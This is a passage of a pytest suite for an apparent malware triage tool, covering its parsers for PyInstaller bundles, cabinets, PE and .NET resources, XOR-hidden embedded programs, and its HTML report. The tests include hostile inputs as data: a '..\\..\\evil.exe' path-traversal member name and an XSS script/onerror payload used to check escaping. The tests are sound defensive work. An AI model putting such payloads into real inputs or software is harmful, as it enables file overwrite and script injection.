                 whole + b"\x00" * 5000):                       # cookie not in the last 4 KiB
        path.write_bytes(data)
        assert pyinstaller_module.locate(path, len(data)) is None
    path.write_bytes(whole)
    assert pyinstaller_module.locate(path, len(whole)) is not None


@needs_pefile
def test_only_a_program_is_opened_as_a_bundle(write):
    whole = build_pyinstaller([("tool", "s", b"\xe3code" * 50, True)])
    report = analyse(write("notes.txt", b"plain text " * 500 + whole))
    assert _pyi(report) is None and not report.children


@needs_pefile
def test_a_member_that_does_not_inflate_is_counted_and_not_staged(write):
    members = [("tool", "s", b"\xe3code" * 50, True), ("data.bin", "x", b"x" * 500, True)]
    archive = bytearray(build_pyinstaller(members))
    archive[len(zlib.compress(b"\xe3code" * 50, 9)) + 2] ^= 0xFF   # inside the second member
    report = analyse(write("tool.exe", build_pe(overlay=bytes(archive))))
    assert _pyi(report)["unreadable"] == 1 and len(report.children) == 1


@needs_pefile
def test_a_bundle_member_cannot_escape_the_staging_directory(write):
    report = analyse(write("tool.exe", _bundle([("..\\..\\evil.exe", "b", build_pe(), False),
                                                ("tool", "s", b"\xe3code", True)])))
    assert [c.filename for c in report.children] == ["evil.exe", "tool"]
    assert report.data["archive"]["refused"][0]["reason"] == "path escapes the container"


def test_a_hostile_table_is_read_in_bounded_time(tmp_path):
    rng = random.Random(91)
    path = tmp_path / "a.bin"
    for table in (rng.randbytes(60000), struct.pack("!IIIIBc", 18, 0, 0, 0, 0, b"x") * 20000,
                  struct.pack("!IIIIBc", 0xFFFFFFF0, 0, 0, 0, 0, b"x")):
        cookie = struct.pack("!8sIIII64s", pyinstaller_module.MAGIC, len(table) + 88, 0,
                             len(table), 312, b"")
        path.write_bytes(table + cookie)
        started = time.monotonic()
        package = pyinstaller_module.locate(path, len(table) + 88)
        problems = []
        found = pyinstaller_module.members(path, package, problems)
        assert len(found) <= 10_000 and time.monotonic() - started < 5
    # An entry that claims no length would otherwise be read again forever.
    table = struct.pack("!IIIIBc", 0, 0, 0, 0, 0, b"x") + bytes(14)
    cookie = struct.pack("!8sIIII64s", pyinstaller_module.MAGIC, len(table) + 88, 0,
                         len(table), 312, b"")
    path.write_bytes(table + cookie)
    problems = []
    assert pyinstaller_module.members(path, pyinstaller_module.locate(path, len(table) + 88),
                                      problems) == []
    assert problems == ["pyinstaller: an entry in the table runs past its end"]


def test_the_table_agrees_with_pyinstallers_own_writer_and_reader(tmp_path):
    """Where PyInstaller is installed: an archive its own writer made reads
    the same here as through its own reader."""
    writers = pytest.importorskip("PyInstaller.archive.writers")
    readers = pytest.importorskip("PyInstaller.archive.readers")
    sources = []
    for name, data in (("payload.bin", random.Random(92).randbytes(5000)),
                       ("notes.txt", b"plain text " * 400)):
        source = tmp_path / name
        source.write_bytes(data)
        sources.append((name, str(source), True, "x"))
    sources.append(("lib/raw.dat", str(tmp_path / "notes.txt"), False, "x"))
    archive = tmp_path / "package"
    writers.CArchiveWriter(str(archive), sources, "python3.dll")
    program = tmp_path / "tool.exe"
    program.write_bytes(build_pe() + archive.read_bytes())
    package = pyinstaller_module.locate(program, program.stat().st_size)
    found = pyinstaller_module.members(program, package, [])
    theirs = readers.CArchiveReader(str(program))
    assert sorted(m.name for m in found) == sorted(theirs.toc)
    for member in found:
        assert pyinstaller_module.read(program, member, 1 << 20)[0] == \
            theirs.extract(member.name)


def test_an_entry_whose_data_is_not_in_the_archive_is_left_out(tmp_path):
    whole = bytearray(build_pyinstaller([("tool", "s", b"\xe3code" * 50, True),
                                         ("data.bin", "x", b"x" * 500, False)]))
    package = pyinstaller_module.locate(_write_bytes(tmp_path, bytes(whole)), len(whole))
    second = package.toc_offset + 32                      # each entry here is 32 bytes
    struct.pack_into("!I", whole, second + 4, package.toc_offset + 100)
    path = _write_bytes(tmp_path, bytes(whole))
    problems = []
    found = pyinstaller_module.members(path, pyinstaller_module.locate(path, len(whole)),
                                       problems)
    assert [m.name for m in found] == ["tool"]
    assert problems == ["pyinstaller: an entry's data lies outside the archive"]


def _write_bytes(tmp_path, data):
    path = tmp_path / "bundle.bin"
    path.write_bytes(data)
    return path


@needs_pefile
def test_a_bundle_member_larger_than_its_allowance_says_so(write):
    report = analyse(write("tool.exe", _bundle([("tool", "s", b"\xe3code", True),
                                                ("big.dat", "x", b"x" * 50000, True)])),
                     config={**DEFAULT_CONFIG, "archive_max_member_bytes": 4096})
    entry = next(e for e in report.data["archive"]["entries"] if e["name"] == "big.dat")
    assert entry["truncated"] and entry["bytes_staged"] == 4096


# v0.7.24: the scan as a page to open in a browser.

from maltriage import html_report


def _page_data(page):
    block = re.search(r'<script type="application/json" id="report-data">(.*?)</script>',
                      page, re.S).group(1)
    return json.loads(block)


def test_a_scan_writes_a_page_with_every_file_and_no_path(tmp_path):
    folder = tmp_path / "private-folder-name"
    folder.mkdir()
    (folder / "invoice.pdf").write_bytes(b"MZ\x90\x00" + b"\x00" * 2048)
    (folder / "notes.txt").write_bytes(b"hello world " * 300)
    out = tmp_path / "report.html"
    assert cli.main(["scan", str(folder), "--html", str(out), "-q"]) == cli.EXIT_FINDINGS
    page = out.read_text(encoding="utf-8")
    data = _page_data(page)
    assert sorted(f["name"] for f in data["files"]) == ["invoice.pdf", "notes.txt"]
    assert data["counts"]["high"] == 1
    invoice = next(f for f in data["files"] if f["name"] == "invoice.pdf")
    assert invoice["findings"][0]["key"] == "extension_mismatch"
    assert len(invoice["sha256"]) == 64
    assert "private-folder-name" not in page and str(tmp_path) not in page


def test_nothing_from_a_sample_can_become_markup(tmp_path):
    """Windows will not name a file `<` or `>`, so the hostile text is put
    where a sample really puts it: a name inside a container, which no
    filesystem has checked, and a finding's detail."""
    hostile = '"><img src=x onerror=alert(1)></script><script>alert(2)</script><!-- &amp;'
    sample = tmp_path / "a.txt"
    sample.write_text("hello world " * 300, encoding="utf-8")
    report = analyse(sample)
    report.filename = '"><img src=x onerror=alert(1)><script>alert(2)<!-- &amp;.txt'
    report.findings.append({"extractor": "strings", "key": "urls_present",
                            "detail": hostile, "severity": "low"})
    member = analyse(sample)
    member.path = f"{report.filename}!/{hostile}"
    report.children.append(member)
    page = html_report.render([report], "0")
    block = re.search(r'id="report-data">(.*?)</script>', page, re.S).group(1)
    assert "<" not in block and ">" not in block and "&" not in block
    assert page.count("</script>") == 2 and "<img" not in page and "<!--" not in page
    shown = _page_data(page)["files"][0]
    assert shown["name"] == report.filename
    assert any(f["detail"] == hostile for f in shown["findings"])
    assert shown["children"][0]["name"] == hostile


def test_the_page_fetches_nothing_and_runs_only_its_own_script():
    page = html_report.render([], "0")
    assert not re.search(r"\b(src|href)\s*=", page)
    assert "@import" not in page and "url(" not in page
    policy = re.search(r'Content-Security-Policy" content="([^"]+)"', page).group(1)
    assert "default-src 'none'" in policy
    script = re.findall(r"<script>(.*?)</script>", page, re.S)
    assert len(script) == 1
    digest = base64.b64encode(hashlib.sha256(script[0].encode("utf-8")).digest()).decode()
    assert f"'sha256-{digest}'" in policy


def test_members_are_drawn_inside_their_container_up_to_a_bound(tmp_path, monkeypatch):
    archive = tmp_path / "bundle.zip"
    with zipfile.ZipFile(archive, "w") as z:
        for n in range(6):
            z.writestr(f"dir/member{n}.txt", "hello " * 50)
    report = analyse(archive)
    data = html_report.payload([report], "0")
    names = sorted(c["name"] for c in data["files"][0]["children"])
    assert names == [f"dir/member{n}.txt" for n in range(6)] and data["dropped"] == 0
    monkeypatch.setattr(html_report, "MAX_NODES", 3)
    data = html_report.payload([report], "0")
    assert len(data["files"][0]["children"]) == 2 and data["dropped"] == 4


# v0.7.25: cabinets, and the archives a program keeps in its resources.

import shutil
import subprocess

from maltriage import cab as cab_module
from maltriage import resources as resources_module
from maltriage.fixtures import build_cab

_CAB_FILES = [("a.txt", b"hello cabinet " * 5000),
              ("dir\\b.bin", random.Random(60).randbytes(70000)),
              ("c.txt", b"last file")]


def _child(report, suffix):
    return next(c for c in report.children if c.path.endswith(suffix))


@pytest.mark.parametrize("compression", ["stored", "mszip", "lzx"])
def test_a_cabinets_files_are_analysed_as_members(write, compression):
    report = analyse(write("a.cab", build_cab(_CAB_FILES, compression)))
    assert report.data["filetype"]["family"] == "cab"
    info = report.data["archive"]["cab"]
    assert info["files"] == 3 and info["unread_files"] == 0
    assert sorted(c.path.split("!/", 1)[1] for c in report.children) == \
        ["a.txt", "c.txt", "dir/b.bin"]
    for name, data in _CAB_FILES:
        child = _child(report, name.replace("\\", "/"))
        assert child.data["hashes"]["sha256"] == hashlib.sha256(data).hexdigest()


@pytest.mark.skipif(shutil.which("cabextract") is None, reason="cabextract not installed")
@pytest.mark.parametrize("compression", ["stored", "mszip", "lzx"])
def test_the_cabinet_reader_agrees_with_cabextract(tmp_path, compression):
    path = tmp_path / "a.cab"
    path.write_bytes(build_cab(_CAB_FILES, compression))
    listing = subprocess.run(["cabextract", "-t", str(path)], capture_output=True,
                             text=True, check=True).stdout
    theirs = {line.split()[0]: line.split()[-1] for line in listing.splitlines() if " OK " in line}
    with path.open("rb") as handle:
        window = cab_module.Window(handle, 0, path.stat().st_size)
        cabinet = cab_module.read(window)
        content = cab_module.folder_bytes(window, cabinet, 0, 1 << 24)
    ours = {m.name.replace("\\", "/"): hashlib.md5(content[m.offset:m.offset + m.size]).hexdigest()
            for m in cabinet.members}
    assert ours == theirs


def test_a_cabinet_name_flagged_utf8_is_read_as_utf8(tmp_path):
    path = tmp_path / "a.cab"
    path.write_bytes(build_cab([("café.txt", b"x" * 10)], "mszip", utf8=True))
    with path.open("rb") as handle:
        assert cab_module.read(cab_module.Window(handle, 0, path.stat().st_size)) \
            .members[0].name == "café.txt"


def test_a_quantum_folder_is_reported_and_its_files_not_read(write):
    data = bytearray(build_cab(_CAB_FILES, "stored"))
    struct.pack_into("<H", data, 36 + 6, 2)              # the folder's compression type
    report = analyse(write("a.cab", bytes(data)))
    assert not report.children
    assert report.data["archive"]["cab"]["unread_files"] == 3
    assert any("Quantum" in note for note in report.data["archive"]["parse_errors"])


def test_every_truncation_and_mutation_of_a_cabinet_is_read_without_raising(tmp_path):
    whole = build_cab(_CAB_FILES, "mszip")
    path = tmp_path / "a.cab"
    rng = random.Random(61)
    started = time.monotonic()
    cases = [whole[:end] for end in range(0, len(whole), 4099)]
    for _ in range(150):
        data = bytearray(whole)
        for _ in range(rng.randint(1, 6)):
            data[rng.randrange(0, 200)] = rng.randrange(256)
        cases.append(bytes(data))
    for data in cases:
        path.write_bytes(data)
        with path.open("rb") as handle:
            window = cab_module.Window(handle, 0, len(data))
            try:
                cabinet = cab_module.read(window)
            except cab_module.CabError:
                continue
            for index in range(len(cabinet.folders)):
                try:
                    out = cab_module.folder_bytes(window, cabinet, index, 1 << 20)
                except cab_module.CabError:
                    continue
                assert len(out) <= 1 << 20
    assert time.monotonic() - started < 30


def _resource_zip(members):
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        for name, data in members:
            archive.writestr(name, data, compress_type=zipfile.ZIP_DEFLATED)
    return buffer.getvalue()


@needs_pefile
def test_archives_in_a_programs_resources_are_opened_and_explain_its_section(write):
    rng = random.Random(62)
    packed = _resource_zip([("payload/setup.msi", rng.randbytes(60000)), ("readme.txt", b"hi")])
    cabinet = build_cab([("blob.bin", rng.randbytes(40000))], "mszip")
    report = analyse(write("setup.exe", build_pe(resources=[(10, packed), (10, cabinet),
                                                            (3, _picture(63))])))
    names = sorted(c.path.split("!/", 1)[1] for c in report.children)
    assert names == ["resource 1.cab/blob.bin", "resource 2.zip/payload/setup.msi",
                     "resource 2.zip/readme.txt"]
    finding = next(f for f in report.findings if f["key"] == "section_entropy_high")
    assert finding["severity"] == "low" and "ZIP and cabinet archive(s)" in finding["detail"]
    resource = next(f for f in report.findings if f["key"] == "resource_archive")
    assert resource["severity"] == "low" and "holding 3 file(s)" in resource["detail"]


@needs_pefile
def test_a_payload_beside_a_resource_archive_keeps_the_section_medium(write):
    rng = random.Random(64)
    report = analyse(write("setup.exe", build_pe(resources=[
        (10, _resource_zip([("a.bin", rng.randbytes(30000))])),
        (10, rng.randbytes(40000))])))
    finding = next(f for f in report.findings if f["key"] == "section_entropy_high")
    assert finding["severity"] == "medium"


@needs_pefile
def test_bytes_that_only_start_like_an_archive_are_not_one(write):
    """A ZIP's first four bytes with no end record, and a cabinet header
    claiming more than its resource holds, before random bytes."""
    rng = random.Random(65)
    cabinet = bytearray(build_cab([("blob.bin", rng.randbytes(40000))], "stored"))
    struct.pack_into("<I", cabinet, 8, len(cabinet) + 5000)
    # An end record whose central directory does not end where it begins.
    record = b"PK\x05\x06" + struct.pack("<HHHHIIH", 0, 0, 1, 1, 46, 7, 0)
    for name, blob in (("a.exe", b"PK\x03\x04" + rng.randbytes(40000)),
                       ("b.exe", bytes(cabinet)),
                       ("c.exe", b"PK\x03\x04" + rng.randbytes(40000) + record)):
        report = analyse(write(name, build_pe(resources=[(10, blob)])))
        assert not report.children, name
        finding = next(f for f in report.findings if f["key"] == "section_entropy_high")
        assert finding["severity"] == "medium", name


def test_the_resource_walk_reads_through_a_handle_and_puts_it_back(tmp_path):
    data = build_pe(resources=[(10, _resource_zip([("a.txt", b"hello " * 100)]))])
    path = tmp_path / "a.exe"
    path.write_bytes(data)
    with path.open("rb") as handle:
        handle.seek(1234)
        found = resources_module.locate(resources_module.handle_reader(handle), len(data))
        assert handle.tell() == 1234
    assert [kind for _, _, kind in found] == ["zip"]
    assert resources_module.locate(resources_module.bytes_reader(build_pe()), 1000) == []


def test_an_mszip_block_without_its_mark_is_not_read(tmp_path):
    data = bytearray(build_cab(_CAB_FILES, "mszip"))
    first = data.index(b"CK")
    data[first:first + 2] = b"XY"
    path = tmp_path / "a.cab"
    path.write_bytes(bytes(data))
    with path.open("rb") as handle:
        window = cab_module.Window(handle, 0, len(data))
        cabinet = cab_module.read(window)
        assert cab_module.folder_bytes(window, cabinet, 0, 1 << 20) == b""
    assert "cab: an MSZIP block does not start with its mark" in cabinet.problems


# v0.7.27: what a .NET assembly's managed resources hold.

from maltriage.fixtures import build_dotnet_resources


def _clr_seh(write, name, managed, config=None):
    report = analyse(write(name, build_pe(managed_resources=managed)),
                     config=config or DEFAULT_CONFIG)
    finding = next((f for f in report.findings if f["key"] == "section_entropy_high"), None)
    clr = next(s for s in report.data["pe"]["sections"] if s["name"] == ".clr")
    return finding, clr, report


def _words(seed, size):
    """Text that deflate compresses and whose compressed form is still hot."""
    rng = random.Random(seed)
    letters = "abcdefghijklmnopqrstuvwxyz"
    vocabulary = ["".join(rng.choice(letters) for _ in range(rng.randint(3, 9)))
                  for _ in range(4000)]
    out = bytearray()
    while len(out) < size:
        out += rng.choice(vocabulary).encode() + b" "
    return bytes(out[:size])


def _raw_deflate(data, level=9):
    packer = zlib.compressobj(level, zlib.DEFLATED, -15)
    return packer.compress(data) + packer.flush()


@needs_pefile
def test_pictures_in_a_dotnet_resources_file_explain_its_section(write):
    rng = random.Random(90)
    entries = [("Icon", "bytes", _picture(91, 9000)), ("Banner", "stream", _picture(92, 9000)),
               ("Logo", "bitmap",
                b"\x00\x01\x00\x00\x00\xff\xff\xff\xff" * 4 + _picture(93, 9000))]
    finding, clr, _ = _clr_seh(write, "app.exe", [build_dotnet_resources(entries)])
    assert finding["severity"] == "low" and ".NET resources" in finding["detail"]
    assert clr["managed_resources"] == 3


@needs_pefile
@pytest.mark.parametrize("shape", ["random byte array", "random raw resource",
                                   "stored deflate", "picture beside a payload"])
def test_a_loader_shaped_resource_keeps_it_medium(write, shape):
    rng = random.Random(94)
    blob = rng.randbytes(40000)
    managed = {
        "random byte array": [build_dotnet_resources([("Payload", "bytes", blob)])],
        "random raw resource": [blob],
        "stored deflate": [_raw_deflate(blob, level=0)],
        "picture beside a payload": [build_dotnet_resources([("Icon", "bytes", _picture(95, 6000)),
                                                             ("Data", "bytes", blob)])],
    }[shape]
    finding, _, _ = _clr_seh(write, "loader.exe", managed)
    assert finding["severity"] == "medium", shape


@needs_pefile
@pytest.mark.parametrize("wrap", ["raw deflate", "gzip"])
def test_compressed_data_that_decodes_and_compresses_is_explained(write, wrap):
    text = _words(96, 200000)
    blob = _raw_deflate(text) if wrap == "raw deflate" else gzip.compress(text, 9)
    finding, clr, _ = _clr_seh(write, "app.exe", [blob])
    assert finding["severity"] == "low", wrap


@needs_pefile
def test_a_zip_among_managed_resources_is_opened_as_members(write):
    rng = random.Random(97)
    packed = _resource_zip([("inner/payload.bin", rng.randbytes(30000)), ("readme.txt", b"hi")])
    finding, _, report = _clr_seh(write, "app.exe", [packed])
    assert finding["severity"] == "low"
    assert sorted(c.path.split("!/", 1)[1] for c in report.children) == \
        ["resource 1.zip/inner/payload.bin", "resource 1.zip/readme.txt"]


def test_every_mutation_of_a_dotnet_resources_file_is_read_without_raising():
    rng = random.Random(98)
    whole = build_dotnet_resources([("A", "bytes", rng.randbytes(3000)),
                                    ("B", "stream", b"x" * 2000),
                                    ("C", "bitmap", b"\x00" * 40)])
    for _ in range(300):
        data = bytearray(whole)
        for _ in range(rng.randint(1, 6)):
            data[rng.randrange(0, 160)] = rng.randrange(256)
        pe = build_pe(managed_resources=[bytes(data)])
        for start, length in resources_module.managed_values(resources_module.bytes_reader(pe),
                                                              len(pe)):
            assert 0 <= start and start + length <= len(pe)
    for end in range(0, len(whole), 97):
        pe = build_pe(managed_resources=[whole[:end]])
        resources_module.managed_values(resources_module.bytes_reader(pe), len(pe))


def _value_lengths(pe):
    return [n for _, n in resources_module.managed_values(resources_module.bytes_reader(pe),
                                                          len(pe))]


def test_managed_resources_padded_to_eight_bytes_are_all_read():
    """The C# compiler pads each managed resource to 8 bytes. A reader that
    took the next length straight after a value of odd length read a few
    zero bytes and part of the real length as a huge number and stopped, so
    only the values before the first odd one were seen (v0.7.28)."""
    blobs = [b"a" * 1001, b"b" * 2003, b"c" * 3005, b"d" * 4000]
    assert _value_lengths(build_pe(managed_resources=blobs)) == [1001, 2003, 3005, 4000]


def test_managed_resources_packed_back_to_back_are_still_read():
    blobs = [b"a" * 1001, b"b" * 2003, b"c" * 3005]
    assert _value_lengths(build_pe(managed_resources=blobs, managed_alignment=1)) == \
        [1001, 2003, 3005]


def test_a_packed_value_whose_next_length_starts_with_zeros_is_not_misread():
    """Packed back to back, the bytes after an odd value are the next
    length, whose low bytes can be zero, as 0x100 is. The padded place is
    taken only when what is there also fits."""
    blobs = [b"a" * 1003, b"b" * 0x100, b"c" * 0x10000]
    assert _value_lengths(build_pe(managed_resources=blobs, managed_alignment=1)) == \
        [1003, 0x100, 0x10000]
    # And only when the bytes skipped are zeros: here the next length is
    # 0x105, and the place 8 bytes on would read it as 1.
    blobs = [b"a" * 1003, bytes(0x105), b"c" * 3000]
    assert _value_lengths(build_pe(managed_resources=blobs, managed_alignment=1)) == \
        [1003, 0x105, 3000]


@needs_pefile
def test_compressed_libraries_after_an_odd_length_one_explain_the_section(write):
    """The shape of the compressed test program: several raw-deflated
    libraries, the first of odd length, so the later ones sit after padding."""
    blobs = [_raw_deflate(_words(seed, 60000)) for seed in (1, 2, 3)]
    blobs[0] += b"\0" if len(blobs[0]) % 2 == 0 else b""
    finding, clr, _ = _clr_seh(write, "app.exe", blobs)
    assert clr["managed_resources"] == 3
    assert finding["severity"] == "low"


@needs_pefile
def test_random_bytes_after_padded_compressed_data_stay_hot(write):
    rng = random.Random(100)
    blobs = [_raw_deflate(_words(7, 30000)) + b"\0", rng.randbytes(120000)]
    finding, clr, _ = _clr_seh(write, "app.exe", blobs)
    assert finding["severity"] == "medium"


def test_the_resources_reader_agrees_with_the_fixture():
    rng = random.Random(99)
    values = [rng.randbytes(3000), b"x" * 2000, b"\x00" * 40]
    blob = build_dotnet_resources([("A", "bytes", values[0]), ("B", "stream", values[1]),
                                   ("C", "bitmap", values[2])])
    found = resources_module.resources_entries(resources_module.bytes_reader(blob), 0, len(blob))
    assert [blob[s:s + n] for s, n in found] == values


# v0.7.32: a whole program inside another, and the signature's own padding.

from maltriage import embedded as embedded_module
from maltriage.embedded import EmbeddedProgramExtractor

_XOR_KEYS = {1: b"\x5a", 2: b"\x5a\x13", 4: b"\x11\x22\x83\x44",
             8: b"\x01\x92\x03\x74\x05\x66\x07\x18", 16: bytes(range(0x81, 0x91))}


def _inner(stub=None):
    program = build_pe(sections=[(".text", SECTION_CODE, _quiet(0x3000))])
    if stub:
        old = b"This program cannot be run in DOS mode"
        assert old in program
        program = program.replace(old, stub.ljust(len(old), b"\x00"))
    return program


def _xor(data, key):
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))


def _embedded(data, chunk=65536, config=None):
    extractor = EmbeddedProgramExtractor()
    config = {**DEFAULT_CONFIG, **(config or {})}
    extractor.begin(Path("x"), {"family": "pe"}, config)
    for at in range(0, len(data), chunk):
        extractor.feed(data[at:at + chunk])
    found = extractor.finish(Path("x"), {"family": "pe"}, config)
    return found, {f["key"]: f for f in extractor.findings(found, config)}


@pytest.mark.parametrize("length", sorted(_XOR_KEYS))
def test_a_program_under_a_repeating_key_is_found_with_its_key_length(length):
    data = _quiet(0x1235) + _xor(_inner(), _XOR_KEYS[length]) + _quiet(0x900)
    found, findings = _embedded(data)
    assert [(p["offset"], p["key_bytes"]) for p in found["programs"]] == [(0x1235, length)]
    assert findings["encoded_program"]["severity"] == "medium"
    assert "embedded_program" not in findings


def test_every_one_byte_key_is_found():
    inner = _inner()[:0x400]
    for key in range(1, 256):
        found, _ = _embedded(b"\x00" * 64 + _xor(inner, bytes([key])))
        assert found["encoded"] == 1, key


def test_a_program_stored_as_it_is_is_low():
    found, findings = _embedded(_quiet(0x700) + _inner() + _inner())
    assert found["count"] == 2 and found["encoded"] == 0
    assert list(findings) == ["embedded_program"]
    assert findings["embedded_program"]["severity"] == "low"


def test_the_other_linkers_sentence_is_known_too():
    inner = _inner(b"This program must be run under Win32")
    assert _embedded(_quiet(99) + _xor(inner, b"\xc3"))[0]["encoded"] == 1


@pytest.mark.parametrize("key", [0x4D, 0x5A, 0xAA])
def test_an_encoder_that_leaves_zeros_and_its_key_alone_is_followed(key):
    """`M` and `Z` are keys too: the header's own letter is then left alone."""
    hidden = bytes(b if b in (0, key) else b ^ key for b in _inner())
    found, _ = _embedded(_quiet(500) + hidden)
    assert [p["keeps_zeros"] for p in found["programs"]] == [True]


def test_the_file_is_not_a_program_inside_itself():
    assert _embedded(_inner())[0]["count"] == 0


def test_the_sentence_without_a_program_around_it_is_not_one():
    """What a linker carries, and what this package's own fixture does."""
    sentence = b"This program cannot be run in DOS mode.\r\r\n$"
    for key in (b"\x00", b"\x5a"):
        assert _embedded(_xor(_quiet(0x800) + sentence + _quiet(0x2000), key))[0]["count"] == 0


@pytest.mark.parametrize("field,value", [
    (0, b"NZ"), (0x3C, b"\xff\xff\x00\x00"), ("pe", b"PX\x00\x00"),
    ("pe+4", b"\x00\x00"), ("pe+6", b"\x00\x00"), ("pe+24", b"\x00\x00")])
def test_a_header_that_makes_no_sense_is_not_a_program(field, value):
    inner = bytearray(_inner())
    pe_at = struct.unpack_from("<I", inner, 0x3C)[0]
    at = field if isinstance(field, int) else pe_at + int(field[3:] or 0)
    inner[at:at + len(value)] = value
    assert _embedded(_quiet(200) + _xor(bytes(inner), b"\x5a"))[0]["count"] == 0


def test_a_program_across_a_block_boundary_is_found_once():
    inner = _xor(_inner(), _XOR_KEYS[4])
    block = embedded_module._BLOCK
    for start in (block - 0x2000, block - 0x800, block - 0x100, block - 0x81, block - 0x50, block - 0x41, block - 8, block):
        found, _ = _embedded(_quiet(start) + inner + _quiet(block))
        assert [p["offset"] for p in found["programs"]] == [start]
        assert found["programs"][0]["length"] == len(inner)


@pytest.mark.parametrize("gap,count", [(0xF00, 1), (0x1000, 0)])
def test_how_far_the_pe_header_may_be_does_not_depend_on_the_blocks(gap, count):
    inner = bytearray(_inner())
    pe_at = struct.unpack_from("<I", inner, 0x3C)[0]
    inner[pe_at:pe_at] = bytes(gap)
    struct.pack_into("<I", inner, 0x3C, pe_at + gap)
    hidden, block = _xor(bytes(inner), _XOR_KEYS[2]), embedded_module._BLOCK
    for start in (300, block - pe_at - gap - 25, block - pe_at - gap - 26, block - 0x100):
        assert _embedded(_quiet(start) + hidden + _quiet(block))[0]["count"] == count


def test_a_flood_of_sentences_is_bounded_and_said():
    sentence = b"This program cannot be run in DOS mode."
    found, _ = _embedded(sentence * 500 + _inner(), config={"embedded_max_candidates": 100})
    assert found["count"] == 0
    assert "100 copies" in found["parse_errors"][0]
    assert "parse_errors" not in _embedded(sentence * 50 + _inner())[0]


def test_a_program_xored_into_quiet_constants_is_held(write):
    """The shape that raised nothing at v0.7.31: no hotter than code."""
    outer = [(".text", SECTION_CODE, _quiet(0x4000))]
    report = analyse(write("a.exe", build_pe(sections=outer + [
        (".rdata", SECTION_RDATA, _quiet(0x4000) + _xor(_inner(), b"\x5a"))])))
    assert _pe_keys(report)["encoded_program"]["severity"] == "medium"
    clean = analyse(write("b.exe", build_pe(sections=outer)))
    assert not {"encoded_program", "embedded_program"} & set(_pe_keys(clean))


def test_only_programs_are_searched(write):
    report = analyse(write("notes.bin", b"\x01\x02\x03" + _quiet(300) + _xor(_inner(), b"\x5a")))
    assert "embedded" not in report.data


def test_the_padding_of_a_signature_is_part_of_it(write):
    """One Program Files program went to medium at v0.7.31: its last hot
    window is in a section, and up to 7 zero bytes of the certificate table's
    padding had joined it."""
    hot = random.Random(11).randbytes(64 * 1024)
    pe = build_pe(sections=[(".text", SECTION_CODE, _quiet(512 * 1024)),
                            (".rdata", SECTION_RDATA, hot)],
                  certificate=build_signature(random.Random(12).randbytes(0x1801)))
    report = analyse(write("a.exe", pe))
    assert report.data["entropy"]["excluded"]["size"] % 8 == 0
    assert _pe_hotspot(report)["severity"] == "low"


# v0.7.33: a program inside a program is opened as a member.

from maltriage.pe import image_length


def _carrying(body, signed=False):
    """A quiet program with `body` in its constants."""
    return build_pe(sections=[(".text", SECTION_CODE, _quiet(0x4000)),
                              (".rdata", SECTION_RDATA, _quiet(0x1003) + body)])


def _hot_program():
    """A small program held by itself: its data is random. Its DOS stub
    sentence is 0x4E bytes in, where Microsoft's linker puts it."""
    program = bytearray(build_pe(sections=[
        (".text", SECTION_CODE, _quiet(0x2000)),
        (".data", SECTION_DATA, random.Random(21).randbytes(0x8000))]))
    program[0x4E:0x80] = program[0x40:0x72]
    program[0x40:0x4E] = b"\x0e\x1f\xba\x0e\x00\xb4\x09\xcd\x21\xb8\x01\x4c\xcd\x21"
    return bytes(program)


def _members_opened(report):
    return [(c.path.split("!/", 1)[1], c.data["hashes"]["sha256"]) for c in report.children]


def _sha256_of(data):
    return hashlib.sha256(data).hexdigest()


@needs_pefile
@pytest.mark.parametrize("length", [0] + sorted(_XOR_KEYS))
def test_a_carried_program_is_analysed_as_the_program_it_is(write, length):
    """Byte for byte, whatever it was under: the member is the program."""
    inner = _hot_program()
    body = _xor(inner, _XOR_KEYS[length]) if length else inner
    report = analyse(write("a.exe", _carrying(body)))
    assert _members_opened(report) == [("program 1.exe", _sha256_of(inner))]
    assert _pe_keys(report.children[0])["section_entropy_high"]["severity"] == "medium"
    assert report.data["archive"]["embedded_programs"]["opened"] == 1


def test_a_program_under_a_key_that_leaves_zeros_alone_is_decoded_too(write):
    inner = _inner()
    hidden = bytes(b if b in (0, 0x5A) else b ^ 0x5A for b in inner)
    assert _members_opened(analyse(write("a.exe", _carrying(hidden)))) == [("program 1.exe", _sha256_of(inner))]


def test_a_large_program_is_decoded_whole(write):
    """Longer than one copy block, so the key has to keep its place."""
    inner = build_pe(sections=[(".text", SECTION_CODE, _quiet(300_001))])
    for key in (_XOR_KEYS[4], _XOR_KEYS[16]):
        assert _members_opened(analyse(write("a.exe", _carrying(_xor(inner, key))))) == \
            [("program 1.exe", _sha256_of(inner))]


def test_a_decoded_program_reads_the_same_in_any_pieces():
    plain, key = random.Random(6).randbytes(1000), bytes(range(1, 17))
    hidden = io.BytesIO(b"xyz" + _xor(plain, key) + b"after")
    for size in (1, 7, 16, 33, 5000):
        source, out = embedded_module.Decoded(hidden, 3, len(plain), key, False), b""
        while piece := source.read(size):
            out += piece
        assert out == plain


def test_what_a_carried_program_does_is_not_said_of_a_clean_one(write):
    report = analyse(write("a.exe", _carrying(build_pe(
        imports=DEMO_IMPORTS, sections=[(".text", SECTION_CODE, _quiet(0x2000))]))))
    assert len(report.children) == 1
    assert report.children[0].severity in ("info", "low")
    assert _pe_keys(report)["embedded_program"]["severity"] == "low"


def test_a_signed_program_is_cut_after_its_signature(write):
    inner = build_pe(sections=[(".text", SECTION_CODE, _quiet(0x2000))], overlay=b"tail" * 99,
                     certificate=build_signature(b"\x01" * 0x500))
    assert _members_opened(analyse(write("a.exe", _carrying(inner + b"\x07" * 500)))) == \
        [("program 1.exe", _sha256_of(inner))]


def test_a_program_inside_a_carried_program_belongs_to_it(write):
    middle = _carrying(_hot_program())
    report = analyse(write("a.exe", _carrying(_xor(middle, b"\x21"))))
    assert _members_opened(report) == [("program 1.exe", _sha256_of(middle))]
    assert _members_opened(report.children[0]) == [("program 1.exe", _sha256_of(_hot_program()))]


def test_a_program_in_an_archive_already_opened_is_not_opened_twice(write):
    archive = io.BytesIO()
    with zipfile.ZipFile(archive, "w", zipfile.ZIP_STORED) as z:
        z.writestr("tool.exe", _hot_program())
    report = analyse(write("a.exe", build_pe(
        sections=[(".text", SECTION_CODE, _quiet(0x4000))],
        resources=[(10, archive.getvalue()), (10, _inner())])))
    assert [name for name, _ in _members_opened(report)] == ["resource 1.zip/tool.exe", "program 2.exe"]
    assert report.data["archive"]["embedded_programs"]["nested"] == 1


def test_a_program_the_file_ends_inside_says_so(write):
    report = analyse(write("a.exe", build_pe(
        sections=[(".text", SECTION_CODE, _quiet(0x4000))], overlay=_hot_program()[:0x3000])))
